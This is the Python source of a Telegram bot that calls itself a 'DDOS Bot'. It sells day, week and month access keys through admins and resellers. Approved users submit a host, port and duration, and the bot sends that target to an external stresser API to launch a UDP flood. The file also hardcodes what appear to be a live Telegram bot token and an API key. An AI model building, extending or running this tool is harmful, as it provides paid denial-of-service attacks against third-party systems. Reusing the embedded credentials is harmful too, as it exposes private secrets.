ebot
from telebot import types
import time
from datetime import datetime, timedelta
import threading
import requests
import json
import random
import os

# Constants
TOKEN = ('6921680287:AAFeMPMcgN-H6-ITV-qGrN4c12UQZMMfsHg')
OWNER_ID = '6281757332'
admins = ['YOUR_ADMIN_ID1', 'YOUR_ADMIN_ID2']  # Add more admin IDs as needed
authorized_users = {}  # To be loaded from users.txt

# Attack API Configuration
API_URL = "https://satellitestress.st/api/v1/attack/start?key=&host=&port=&time=&method="  # Change to your API endpoint
API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"  # Your API authentication key

# Cooldown tracking
cooldowns = {}
cooldown_duration = 0  # Default cooldown duration in seconds

# Files
LOG_FILE = 'log.txt'
USERS_FILE = 'users.txt'
ADMIN_BALANCE_FILE = 'admin_balance.txt'
MAX_ATTACK_TIME_FILE = 'max_attack_time.txt'
COOLDOWN_FILE = 'cooldown.txt'
KEY_PRICES_FILE = 'key_prices.txt'

# Initialize bot
bot = telebot.TeleBot('6921680287:AAFeMPMcgN-H6-ITV-qGrN4c12UQZMMfsHg')

# Load key prices
def load_key_prices():
    prices = {'day': 100, 'week': 350, 'month': 750}  # Default prices
    try:
        with open(KEY_PRICES_FILE, 'r') as file:
            for line in file:
                key_type, price = line.strip().split(',')
                prices[key_type] = int(price)
    except FileNotFoundError:
        save_key_prices(prices)
    return prices

def save_key_prices(prices):
    with open(KEY_PRICES_FILE, 'w') as file:
        for key_type, price in prices.items():
            file.write(f"{key_type},{price}\n")

key_prices = load_key_prices()

# load authorized users
def load_authorized_users():
    try:
        with open(USERS_FILE, 'r') as file:
            for line in file:
                user_id, username, expiry = line.strip().split(',')
                authorized_users[int(user_id)] = {'username': username, 'expiry': expiry}
    except FileNotFoundError:
        pass

def save_authorized_users():
    with open(USERS_FILE, 'w') as file:
        for user_id, info in authorized_users.items():
            file.write(f"{user_id},{info['username']},{info['expiry']}\n")

# Load admin balances
def load_admin_balances():
    admin_balances = {}
    try:
        with open(ADMIN_BALANCE_FILE, 'r') as file:
            for line in file:
                admin_id, balance = line.strip().split(',')
                admin_balances[int(admin_id)] = int(balance)
    except FileNotFoundError:
        pass
    return admin_balances

def save_admin_balances(admin_balances):
    with open(ADMIN_BALANCE_FILE, 'w') as file:
        for admin_id, balance in admin_balances.items():
            file.write(f"{admin_id},{balance}\n")

# Load max attack time
def load_max_attack_time():
    try:
        with open(MAX_ATTACK_TIME_FILE, 'r') as file:
            return int(file.read().strip())
    except FileNotFoundError:
        return 500  # Default maximum attack time

def save_max_attack_time(max_time):
    with open(MAX_ATTACK_TIME_FILE, 'w') as file:
        file.write(str(max_time))

# Load cooldown duration
def load_cooldown_duration():
    try:
        with open(COOLDOWN_FILE, 'r') as file:
            return int(file.read().strip())
    except FileNotFoundError:
        return 0  # Default cooldown duration

def save_cooldown_duration(duration):
    with open(COOLDOWN_FILE, 'w') as file:
        file.write(str(duration))

admin_balances = load_admin_balances()
max_attack_time = load_max_attack_time()
cooldown_duration = load_cooldown_duration()

# Attack handling function with API integration
def send_attack_to_api(target, port, duration, method="UDP-BIG"):
    """
    Send attack request to the API endpoint
    """
    try:
        # Prepare the payload
        payload = {
            "target": target,
            "port": int(port),
            "duration": int(duration),
            "method": method,
            "timestamp": datetime.now().isoformat()
        }
        
        # Headers for API authentication
        headers = {
            "Authorization": f"Bearer {API_KEY}",
            "Content-Type": "application/json"
        }
        
        # Send request to API
        response = requests.post(
            API_URL,
            json=payload,
            headers=headers,
            timeout=10
        )
        
        # Check if request was successful
        if response.status_code == 200:
            result = response.json()
            return True, result.get("message", "Attack initiated successfully")
        else:
            return False, f"API Error: {response.status_code} - {response.text}"
            
    except requests.exceptions.Timeout:
        return False, "API request timeout"
    except requests.exceptions.ConnectionError:
        return False, "Cannot connect to attack API server"
    except Exception as e:
        return False, f"Error sending attack: {str(e)}"

# Alternative: Direct attack simulation (if no API available)
def simulate_attack(target, port, duration):
    """
    Simulate attack locally (for testing without API)
    """
    def attack_thread():
        end_time = time.time() + duration
        attack_id = random.randint(10000, 99999)
        
        # Log attack start
        log_entry = f"[{datetime.now()}] Attack #{attack_id} started on {target}:{port} for {duration}s"
        with open(LOG_FILE, 'a') as f:
            f.write(log_entry + "\n")
        
        # Simulate attack duration
        while time.time() < end_time:
            remaining = int(end_time - time.time())
            if remaining % 10 == 0:  # Log every 10 seconds
                with open(LOG_FILE, 'a') as f:
                    f.write(f"[{datetime.now()}] Attack #{attack_id}: {remaining}s remaining\n")
            time.sleep(1)
        
        # Log attack end
        log_entry = f"[{datetime.now()}] Attack #{attack_id} completed on {target}:{port}"
        with open(LOG_FILE, 'a') as f:
            f.write(log_entry + "\n")
    
    # Start attack in background thread
    thread = threading.Thread(target=attack_thread)
    thread.start()
    return True, "Attack simulation started"

# Help command
@bot.message_handler(commands=['help'])
def help_command(message):
    user_id = message.chat.id
    role = "User"
    
    if str(user_id) == OWNER_ID:
        role = "Owner"
    elif str(user_id) in admins:
        role = "Admin"
    
    help_text = f"""📚 **Help Menu - {role}** 📚

🎯 **Attack Commands:**
• Click '🚀 Attack' button
• Format: host port time
• Example: 192.168.1.1 80 60

👤 **User Commands:**
• /start or /menu - Show main menu
• /help - Show this help menu
• /myinfo - Check your account info

"""

    if role in ["Admin", "Owner"]:
        help_text += """👑 **Admin Commands:**
• /approve <user_id> <duration> - Approve user (day/week/month)
• /removeuser <user_id> - Remove user approval
• /allusers - View all approved users
• /adminbalance - Check your admin balance
• /viewlogs - View attack logs

"""

    if role == "Owner":
        help_text += """🚀 **Owner Only Commands:**
• /setmaxattacktime <seconds> - Set max attack duration
• /setcooldown <seconds> - Set attack cooldown
• /setkeyprice <type> <price> - Set key prices (day/week/month)
• /addadminbalance <id> <amount> - Add admin balance
• /removeadminbalance <id> <amount> - Remove admin balance
• /addadmin <id> - Add new admin
• /removeadmin <id> - Remove admin
• /adduserbalance <id> <amount> - Add balance to user

"""

    help_text += """💡 **Tips:**
• Attacks have no balance limits
• Cooldown applies between attacks
• Approval expires after purchased time
• Contact  for reseller ship

✅ **Bot is ready for use!**"""
    
    bot.send_message(message.chat.id, help_text, parse_mode='Markdown')

# Function to handle the main menu
@bot.message_handler(commands=['start', 'menu'])
def send_welcome(message):
    user_id = message.chat.id
    
    # Check if admin
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        admin_bal = admin_balances.get(user_id, 0)
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
        btn_attack = types.KeyboardButton('🚀 Attack')
        btn_reseller = types.KeyboardButton('💼 ResellerShip')
        btn_info = types.KeyboardButton('ℹ️ My Info')
        markup.row(btn_attack)
        markup.row(btn_reseller, btn_info)
        bot.send_message(message.chat.id, f"Welcome Admin! Your balance: {admin_bal} units\nUse /help for commands", reply_markup=markup)
    else:
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
        btn_attack = types.KeyboardButton('🚀 Attack')
        btn_reseller = types.KeyboardButton('💼 ResellerShip')
        btn_info = types.KeyboardButton('ℹ️ My Info')
        markup.row(btn_attack)
        markup.row(btn_reseller, btn_info)
        bot.send_message(message.chat.id, "🎉 **Welcome to the DDOS Bot!** 🎉\n\n"
        "You're about to unlock powerful features, but before you can start, you'll need approval from an admin.\n\n"
        "To get started, simply reach out to an admin or the owner to gain access to the bot's full potential.\n\n"
        "🚀 **Excited to get started?** Contact an admin for approval and you'll be ready to go!\n"
        "👉 **Remember, only approved users can access the /attack command!", reply_markup=markup)

# Approve user command (for admins and owner)
@bot.message_handler(commands=['approve'])
def approve_user(message):
    user_id = message.chat.id
    
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, 
            "📝 **Approve User**\n\n"
            "Please enter user details in one of these formats:\n"
            "• `123456789 day`\n"
            "• `123456789 week`\n"
            "• `123456789 month`\n\n"
            "Example: `6022061580 day`",
            parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_approve_user)
    else:
        bot.send_message(message.chat.id, "❌ You don't have permission to use this command!")

def process_approve_user(message):
    try:
        parts = message.text.split()
        if len(parts) != 2:
            bot.send_message(message.chat.id, "❌ Invalid format! Use: `user_id duration_type`\nExample: `123456789 day`", parse_mode='Markdown')
            return
        
        target_user_id, duration_type = int(parts[0]), parts[1].lower()
        
        if duration_type not in ['day', 'week', 'month']:
            bot.send_message(message.chat.id, "❌ Invalid duration! Use: `day`, `week`, or `month`", parse_mode='Markdown')
            return
        
        # Get admin balance
        admin_id = message.chat.id
        admin_bal = admin_balances.get(admin_id, 0)
        price = key_prices.get(duration_type, 0)
        
        # Check if admin has enough balance
        if admin_bal < price:
            bot.send_message(message.chat.id, f"❌ Insufficient balance! Need {price} units, you have {admin_bal} units")
            return
        
        # Calculate expiry
        if duration_type == 'day':
            expiry_date = (datetime.now() + timedelta(days=1)).strftime('%Y-%m-%d')
        elif duration_type == 'week':
            expiry_date = (datetime.now() + timedelta(weeks=1)).strftime('%Y-%m-%d')
        else:  # month
            expiry_date = (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d')
        
        # Get username
        try:
            username = bot.get_chat(target_user_id).username or str(target_user_id)
        except:
            username = str(target_user_id)
        
        # Deduct from admin balance
        admin_balances[admin_id] -= price
        save_admin_balances(admin_balances)
        
        # Add user to authorized list
        authorized_users[target_user_id] = {'username': username, 'expiry': expiry_date}
        save_authorized_users()
        
        # Notify admin
        bot.send_message(message.chat.id, 
            f"✅ **User Approved Successfully!**\n\n"
            f"👤 User: @{username}\n"
            f"🆔 ID: `{target_user_id}`\n"
            f"🔑 Plan: {duration_type.upper()}\n"
            f"⏳ Expiry: {expiry_date}\n"
            f"💰 Cost: {price} units\n"
            f"💳 Your Balance: {admin_balances[admin_id]} units",
            parse_mode='Markdown')
        
        # Notify user
        try:
            bot.send_message(target_user_id, 
                f"✅ **You have been approved!** 🎉\n\n"
                f"🔑 Plan: {duration_type.upper()}\n"
                f"⏳ Expiry: {expiry_date}\n"
                f"🚀 You can now use unlimited attacks!\n"
                f"💡 Use /start to begin attacking!",
                parse_mode='Markdown')
        except:
            pass
            
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ Error: {str(e)}")

# Remove user command
@bot.message_handler(commands=['removeuser'])
def remove_user(message):
    user_id = message.chat.id
    
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, 
            "📝 **Remove User**\n\n"
            "Please enter the user ID to remove:\n"
            "Example: `6022061580`",
            parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_remove_user)
    else:
        bot.send_message(message.chat.id, "❌ You don't have permission to use this command!")

def process_remove_user(message):
    try:
        target_user_id = int(message.text.strip())
        
        if target_user_id in authorized_users:
            user_info = authorized_users[target_user_id]
            del authorized_users[target_user_id]
            save_authorized_users()
            
            bot.send_message(message.chat.id, 
                f"✅ **User Removed Successfully!**\n\n"
                f"👤 User: @{user_info['username']}\n"
                f"🆔 ID: `{target_user_id}`\n"
                f"⏳ Previous Expiry: {user_info['expiry']}",
                parse_mode='Markdown')
            
            # Notify user
            try:
                bot.send_message(target_user_id, 
                    f"❌ **Your access has been revoked!**\n\n"
                    f"Your approval has been removed by an admin.\n"
                    f"Contact an admin for more information.",
                    parse_mode='Markdown')
            except:
                pass
        else:
            bot.send_message(message.chat.id, f"❌ User ID `{target_user_id}` not found in authorized list!", parse_mode='Markdown')
            
    except ValueError:
        bot.send_message(message.chat.id, "❌ Invalid user ID! Please enter a number.", parse_mode='Markdown')
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ Error: {str(e)}")

# View all users command
@bot.message_handler(commands=['allusers'])
def all_users(message):
    user_id = message.chat.id
    
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        if not authorized_users:
            bot.send_message(message.chat.id, "📋 No authorized users found.")
            return
        
        response = "📋 **Authorized Users List** 📋\n\n"
        for user_id, info in authorized_users.items():
            response += f"🆔 ID: `{user_id}`\n"
            response += f"👤 Username: @{info['username']}\n"
            response += f"⏳ Expiry: {info['expiry']}\n"
            response += "─" * 20 + "\n"
            
            if len(response) > 3500:
                bot.send_message(message.chat.id, response, parse_mode='Markdown')
                response = ""
        
        if response:
            bot.send_message(message.chat.id, response, parse_mode='Markdown')
    else:
        bot.send_message(message.chat.id, "❌ You don't have permission to use this command!")

# Check admin balance
@bot.message_handler(commands=['adminbalance'])
def check_admin_balance(message):
    user_id = message.chat.id
    
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        balance = admin_balances.get(user_id, 0)
        bot.send_message(message.chat.id, f"💰 **Your Admin Balance:** `{balance}` units", parse_mode='Markdown')
    else:
        bot.send_message(message.chat.id, "❌ You are not an admin!")

# View logs command
@bot.message_handler(commands=['viewlogs'])
def view_logs(message):
    user_id = message.chat.id
    
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        try:
            with open(LOG_FILE, 'r') as file:
                logs = file.readlines()
                if logs:
                    log_text = "".join(logs[-20:])
                    if len(log_text) > 4000:
                        for i in range(0, len(log_text), 4000):
                            bot.send_message(message.chat.id, f"📋 **Attack Logs:**\n\n{log_text[i:i+4000]}", parse_mode='Markdown')
                    else:
                        bot.send_message(message.chat.id, f"📋 **Last 20 Attack Logs:**\n\n{log_text}", parse_mode='Markdown')
                else:
                    bot.send_message(message.chat.id, "📋 Log file is empty.")
        except FileNotFoundError:
            bot.send_message(message.chat.id, "📋 Log file not found.")
    else:
        bot.send_message(message.chat.id, "❌ You don't have permission to use this command!")

# Function to handle attack button press
@bot.message_handler(func=lambda message: message.text == '🚀 Attack')
def attack_info(message):
    user_id = message.chat.id
    
    # Check if user is authorized and not expired
    if user_id in authorized_users:
        # Check expiry
        expiry_date = authorized_users[user_id]['expiry']
        if datetime.now() > datetime.strptime(expiry_date, '%Y-%m-%d'):
            bot.send_message(message.chat.id, "❌ Your approval has expired! Please contact an admin to renew.")
            return
            
        current_time = time.time()
        cooldown_end = cooldowns.get(user_id, 0)
        if current_time < cooldown_end:
            wait_time = cooldown_end - current_time
            bot.send_message(message.chat.id, f"⏰ You must wait {wait_time:.2f} seconds before initiating another attack.")
        else:
            bot.send_message(message.chat.id, "🎯 **Enter Attack Details**\n\nPlease provide in format:\n`<HOST> <PORT> <TIME>`\n\nExample: `192.168.1.1 80 60`", parse_mode='Markdown')
            bot.register_next_step_handler(message, process_attack_details)
    else:
        response = """🚫 **Unauthorized Access!** 🚫

Oops! It seems like you don't have permission to use the attack command. To gain access:

👉 Contact an Admin or the Owner for approval
🌟 Purchase approval from an admin
💬 Chat with an admin to get started

🚀 Ready to supercharge your experience? Contact !"""
        bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Function to process attack details
def process_attack_details(message):
    try:
        parts = message.text.split()
        if len(parts) != 3:
            bot.send_message(message.chat.id, "❌ Invalid format! Please provide: `<HOST> <PORT> <TIME>`", parse_mode='Markdown')
            return
            
        target, port, duration = parts
        duration = int(duration)
        
        # Validate duration
        if duration <= 240:
            bot.send_message(message.chat.id, "❌ Duration must be greater than 0 seconds.")
            return
            
        if duration > max_attack_time:
            bot.send_message(message.chat.id, f"❌ Invalid time limit. The attack time must be less than or equal to {max_attack_time} seconds.")
            return
        
        # Validate port
        try:
            port = int(port)
            if port < 1 or port > 65535:
                bot.send_message(message.chat.id, "❌ Invalid port number. Port must be between 1 and 65535.")
                return
        except ValueError:
            bot.send_message(message.chat.id, "❌ Invalid port. Port must be a number.")
            return
        
        user_id = message.chat.id
        
        # Check expiry again
        expiry_date = authorized_users[user_id]['expiry']
        if datetime.now() > datetime.strptime(expiry_date, '%Y-%m-%d'):
            bot.send_message(message.chat.id, "❌ Your approval has expired! Please contact an admin to renew.")
            return
     # Set cooldown
        cooldowns[user_id] = time.time() + cooldown_duration
        
        # Send attack to API
        success, message_response = send_attack_to_api(target, port, duration)
        
        if success:
            # Log the attack
            log_attack(user_id, target, port, duration)
            # Start the attack visualization
            send_dynamic_dots(message.chat.id, duration, target, port)
        else:
            bot.send_message(message.chat.id, f"❌ Attack failed: {message_response}")
            
    except ValueError:
        bot.send_message(message.chat.id, "❌ Invalid time format. Please enter a valid number for duration.")
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ An error occurred: {str(e)}")

def log_attack(user_id, target, port, duration):
    username = authorized_users[user_id]['username']
    with open(LOG_FILE, 'a') as file:
        file.write(f"{datetime.now()}: User {username} (ID: {user_id}) attacked {target}:{port} for {duration} seconds\n")

# Function to send dynamic dots message
def send_dynamic_dots(chat_id, duration, target, port):
    def dynamic_dots(message_id):
        max_dots = 7
        dots = ""
        end_time = time.time() + duration
        
        # Animation phases
        phases = ["Starting", "In Progress", "Ongoing", "Continuing", "Persisting", "Executing"]
        phase_index = 0
        phase_duration = duration / len(phases) if len(phases) > 0 else duration
        
        next_phase_time = time.time() + phase_duration
        
        while time.time() < end_time:
            elapsed = int(time.time() - (end_time - duration))
            remaining = int(end_time - time.time())
            
            # Update phase based on elapsed time
            if time.time() >= next_phase_time and phase_index < len(phases) - 1:
                phase_index += 1
                next_phase_time = time.time() + phase_duration
            
            # Animate dots
            dots = "." * ((elapsed % (max_dots * 2)) // 2 + 1)
            
            # Calculate percentage
            percentage = (elapsed / duration) * 100
            
            try:
                bot.edit_message_text(
                    f"🚀 **Attack Started Successfully!** 🚀\n\n"
                    f"🔹 **Target:** `{target}:{port}`\n"
                    f"⏱️ **Duration:** `{duration}s`\n"
                    f"📊 **Elapsed:** `{elapsed}s` | **Remaining:** `{remaining}s`\n"
                    f"📈 **Progress:** `{percentage:.1f}%`\n"
                    f"🔧 **Method:** `VVIP || BOT`\n"
                    f"🔥 **Status:** `{phases[phase_index]}{dots}`",
                    chat_id, message_id,
                    parse_mode='Markdown'
                )
                time.sleep(1)  # Update every second
            except Exception as e:
                # Ignore edit errors if message is deleted or too many edits
                pass
        
        # Final message
        try:
            bot.edit_message_text(
                f"✅ **Attack Completed Successfully!** ✅\n\n"
                f"🔹 **Target:** `{target}:{port}`\n"
                f"⏱️ **Total Duration:** `{duration}s`\n"
                f"🔧 **Method:** `VVIP || BOT`\n"
                f"🎯 **Status:** `Attack finished`\n\n"
                f"💡 Start a new attack using the Attack button!",
                chat_id, message_id,
                parse_mode='Markdown'
            )
        except Exception as e:
            pass

    # Send initial message
    msg = bot.send_message(chat_id, 
        f"🚀 **Attack Started Successfully!** 🚀\n\n"
        f"🔹 **Target:** `{target}:{port}`\n"
        f"⏱️ **Duration:** `{duration}s`\n"
        f"🔧 **Method:** `VVIP || BOT`\n"
        f"🔥 **Status:** `Attack is starting`",
        parse_mode='Markdown'
    )
    # Start thread to update the message with dots
    thread = threading.Thread(target=dynamic_dots, args=(msg.message_id,))
    thread.daemon = True
    thread.start()

# Function to handle resellership button press
@bot.message_handler(func=lambda message: message.text == '💼 ResellerShip')
def resellership_info(message):
    bot.send_message(message.chat.id, "💼 **ResellerShip**\n\nContact  for reseller ship and partnership opportunities!", parse_mode='Markdown')

# Function to handle "ℹ️ My Info" button press
@bot.message_handler(func=lambda message: message.text == 'ℹ️ My Info')
def my_info(message):
    user_id = message.from_user.id
    role = "User"
    if str(user_id) == OWNER_ID:
        role = "🚀 OWNER 🚀"
    elif str(user_id) in admins:
        role = "👑 Admin 👑"

    if user_id in authorized_users:
        user_info = authorized_users[user_id]
        username = user_info['username']
        expiry_date = user_info['expiry']
        days_left = (datetime.strptime(expiry_date, '%Y-%m-%d') - datetime.now()).days
        response = (f"👤 **User Info** 👤\n\n"
                    f"🔖 **Role:** `{role}`\n"
                    f"🆔 **User ID:** `{user_id}`\n"
                    f"👤 **Username:** @{username}\n"
                    f"⏳ **Approval Expiry:** `{expiry_date}`\n"
                    f"📅 **Days Left:** `{days_left}` days\n"
                    f"🚀 **Attacks:** `Unlimited` (No balance limits)")
    else:
        username = message.from_user.username if message.from_user.username else "Not Available"
        admin_bal = admin_balances.get(user_id, 0) if (str(user_id) in admins or str(user_id) == OWNER_ID) else 0
        if role != "User":
            response = (f"👤 **Admin Info** 👤\n\n"
                        f"🔖 **Role:** `{role}`\n"
                        f"🆔 **User ID:** `{user_id}`\n"
                        f"👤 **Username:** @{username}\n"
                        f"💰 **Admin Balance:** `{admin_bal}` units")
        else:
            response = (f"👤 **User Info** 👤\n\n"
                        f"🔖 **Role:** `{role}`\n"
                        f"🆔 **User ID:** `{user_id}`\n"
                        f"👤 **Username:** @{username}\n"
                        f"⏳ **Approval Expiry:** `Not Applicable`\n"
                        f"💡 **Status:** `Not Approved`")
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Owner only commands
@bot.message_handler(commands=['setmaxattacktime'])
def set_max_attack_time(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "⚙️ **Set Maximum Attack Time**\n\nEnter time in seconds (e.g., 500):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_max_attack_time)
    else:
        bot.send_message(message.chat.id, "❌ Only the owner can use this command!")

def process_max_attack_time(message):
    try:
        global max_attack_time
        max_attack_time = int(message.text)
        save_max_attack_time(max_attack_time)
        bot.send_message(message.chat.id, f"✅ Maximum attack time set to `{max_attack_time}` seconds.", parse_mode='Markdown')
    except ValueError:
        bot.send_message(message.chat.id, "❌ Invalid input. Please enter a number.")

@bot.message_handler(commands=['setcooldown'])
def set_cooldown_duration(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "⚙️ **Set Cooldown Duration**\n\nEnter time in seconds (e.g., 30):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_cooldown_duration)
    else:
        bot.send_message(message.chat.id, "❌ Only the owner can use this command!")

def process_cooldown_duration(message):
    try:
        global cooldown_duration
        cooldown_duration = int(message.text)
        save_cooldown_duration(cooldown_duration)
        bot.send_message(message.chat.id, f"✅ Cooldown duration set to `{cooldown_duration}` seconds.", parse_mode='Markdown')
    except ValueError:
        bot.send_message(message.chat.id, "❌ Invalid input. Please enter a number.")

@bot.message_handler(commands=['setkeyprice'])
def set_key_price(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "💰 **Set Key Price**\n\nEnter key type and price (e.g., `day 100` or `week 500`):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_set_key_price)
    else:
        bot.send_message(message.chat.id, "❌ Only the owner can use this command!")

def process_set_key_price(message):
    try:
        key_type, price = message.text.split()
        price = int(price)
        
        if key_type not in ['day', 'week', 'month']:
            bot.send_message(message.chat.id, "❌ Invalid key type. Use: `day`, `week`, or `month`", parse_mode='Markdown')
            return
        
        key_prices[key_type] = price
        save_key_prices(key_prices)
        bot.send_message(message.chat.id, f"✅ {key_type.upper()} key price set to `{price}` units", parse_mode='Markdown')
    except:
        bot.send_message(message.chat.id, "❌ Invalid format. Use: `day 100`", parse_mode='Markdown')

@bot.message_handler(commands=['addadminbalance'])
def add_admin_balance(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "💰 **Add Admin Balance**\n\nEnter admin ID and amount (e.g., `123456789 1000`):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_add_admin_balance)
    else:
        bot.send_message(message.chat.id, "❌ Only the owner can use this command!")

def process_add_admin_balance(message):
    try:
        admin_id, amount = message.text.split()
        admin_id = int(admin_id)
        amount = int(amount)
        
        if admin_id not in admin_balances:
            admin_balances[admin_id] = 0
        
        admin_balances[admin_id] += amount
        save_admin_balances(admin_balances)
        bot.send_message(message.chat.id, f"✅ Added `{amount}` units to admin `{admin_id}`\n💰 New balance: `{admin_balances[admin_id]}` units", parse_mode='Markdown')
    except:
        bot.send_message(message.chat.id, "❌ Invalid format. Use: `admin_id amount`", parse_mode='Markdown')

@bot.message_handler(commands=['removeadminbalance'])
def remove_admin_balance(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "💰 **Remove Admin Balance**\n\nEnter admin ID and amount to remove (e.g., `123456789 500`):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_remove_admin_balance)
    else:
        bot.send_message(message.chat.id, "❌ Only the owner can use this command!")

def process_remove_admin_balance(message):
    try:
        admin_id, amount = message.text.split()
        admin_id = int(admin_id)
        amount = int(amount)
        
        if admin_id in admin_balances:
            admin_balances[admin_id] = max(0, admin_balances[admin_id] - amount)
            save_admin_balances(admin_balances)
            bot.send_message(message.chat.id, f"✅ Removed `{amount}` units from admin `{admin_id}`\n💰 New balance: `{admin_balances[admin_id]}` units", parse_mode='Markdown')
        else:
            bot.send_message(message.chat.id, "❌ Admin not found in balance records.")
    except:
        bot.send_message(message.chat.id, "❌ Invalid format. Use: `admin_id amount`", parse_mode='Markdown')

@bot.message_handler(commands=['adduserbalance'])
def add_user_balance(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "💰 **Add User Balance**\n\nEnter user ID and amount to add (e.g., `123456789 500`):\n\nNote: Users now have unlimited attacks, but this can be used for future features.", parse_mode='Markdown')
        bot.register_next_step_handler(msg, process_add_user_balance)
    else:
        bot.send_message(message.chat.id, "❌ Only the owner can use this command!")

def process_add_user_balance(message):
    try:
        user_id, amount = message.text.split()
        user_id = int(user_id)
        amount = int(amount)
        
        # Note: User balance feature is not active since users have unlimited attacks
        # This is kept for potential future features
        bot.send_message(message.chat.id, f"⚠️ **Note:** Users now have unlimited attacks with no balance limits.\n\nIf you want to add balance for other features, the value would be: `{amount}` units for user `{user_id}`", parse_mode='Markdown')
    except:
        bot.send_message(message.chat.id, "❌ Invalid format. Use: `user_id amount`", parse_mode='Markdown')

# Load initial data
load_authorized_users()

# Start polling with error handling
while True:
    try:
        print("🤖 Bot started successfully!")
        print("📊 Users can attack unlimited times once approved")
        print(f"👑 Owner ID: {OWNER_ID}")
        print(f"👥 Admins: {admins}")
        print("-" * 50)
        bot.infinity_polling(timeout=60, long_polling_timeout=60)
    except Exception as e:
        print(f"❌ Error: {e}")
        time.sleep(15)